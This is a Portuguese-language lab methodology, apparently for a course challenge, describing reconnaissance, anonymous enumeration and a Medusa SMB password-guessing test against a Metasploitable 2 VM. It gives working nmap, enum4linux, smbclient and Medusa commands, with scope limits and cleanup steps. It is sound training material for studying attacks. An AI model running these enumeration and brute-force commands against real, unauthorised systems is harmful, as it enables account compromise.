# Metodologia de execução

## 1. Escopo

- **Alvo autorizado:** somente a VM Metasploitable 2 do laboratório.
- **Serviço avaliado:** SMB, normalmente associado às portas TCP 139 e 445.
- **Objetivo:** avaliar, de forma controlada, a resistência da autenticação a uma wordlist pequena.
- **Fora do escopo:** qualquer outro host, rede, serviço ou conta real.
- **Cenário escolhido:** SMB. Os cenários FTP e DVWA citados como exemplos no desafio da DIO não foram executados; a atividade permite adaptação do escopo com documentação dos testes e aprendizados.

## 2. Reconhecimento

No Kali:

```bash
export ALVO="192.168.77.20"
nmap -sV -p 139,445 "$ALVO" -oN logs/nmap-smb.txt
```

O laboratório identificou as portas TCP 139 e 445 abertas e o serviço Samba `smbd 3.X - 4.X`. A versão exata não foi determinada.

## 3. Enumeração

```bash
enum4linux -U "$ALVO" | tee logs/enum4linux-users.txt
enum4linux -S "$ALVO" | tee logs/enum4linux-shares.txt
smbclient -L "//$ALVO" -N | tee logs/smb-shares-anon.txt
```

No laboratório, a sessão anônima foi aceita, 35 nomes de contas foram enumerados e o compartilhamento `tmp` pôde ser mapeado e listado sem autenticação. O conteúdo dos itens não foi aberto.

## 4. Conta controlada para o teste

Os comandos abaixo devem ser executados **no Metasploitable 2**, não no Kali. Crie uma conta exclusiva para o laboratório, caso ainda não exista:

```bash
sudo useradd -m -s /bin/bash labuser
sudo smbpasswd -a labuser
sudo smbpasswd -e labuser
```

Defina uma senha fictícia e exclusiva para o laboratório no prompt do Samba. Não reutilize senhas pessoais ou corporativas e não registre o segredo em arquivos públicos.

No Kali, valide a autenticação e o compartilhamento pessoal:

```bash
smbclient -L "//$ALVO" -U labuser
smbclient "//$ALVO/labuser" -U labuser -c 'ls'
```

No teste realizado, a autenticação foi aceita e foram listados `.profile`, `.bashrc` e `.bash_logout` no compartilhamento pessoal.

## 5. Wordlists e Medusa

As listas deste repositório representam somente os três candidatos fictícios testados contra a conta descartável `labuser`. Não as utilize fora do laboratório.

Verifique o módulo SMBNT:

```bash
medusa -M smbnt -q
```

Comando equivalente ao teste realizado:

```bash
medusa -h "$ALVO" \
  -u labuser \
  -P wordlists/passwords_smb.txt \
  -M smbnt \
  -t 1 \
  -f \
  -O /tmp/medusa-smb-lab.log
```

- `-h`: host do laboratório.
- `-u`: usuário único avaliado.
- `-P`: arquivo com candidatos de senha.
- `-M smbnt`: módulo SMB/NTLM.
- `-t 1`: uma tentativa simultânea.
- `-f`: interrompe o teste após uma combinação válida.
- `-O`: arquivo de saída local.

No laboratório, Medusa v2.3 exibiu `ACCOUNT FOUND` e `SUCCESS` para `labuser`. O log local contém dados de autenticação e não deve ser publicado sem sanitização.

## 6. Validação com smbclient

A autenticação e a listagem do compartilhamento pessoal `labuser` foram confirmadas com smbclient.

O Medusa também reportou `ADMIN$ - Access Allowed`, mas uma tentativa direta de listar `ADMIN$` com smbclient retornou `NT_STATUS_NETWORK_ACCESS_DENIED listing \\*`. O acesso administrativo ao conteúdo de `ADMIN$` não foi confirmado de forma independente; essa divergência está registrada no relatório.

## 7. Encerramento

- Revisar os logs e remover credenciais antes de compartilhar qualquer evidência.
- Não publicar o log bruto do Medusa.
- Não incluir dados pessoais ou credenciais reais.
- Restaurar o snapshot do Metasploitable 2 quando terminar.
- Registrar limitações e recomendações.
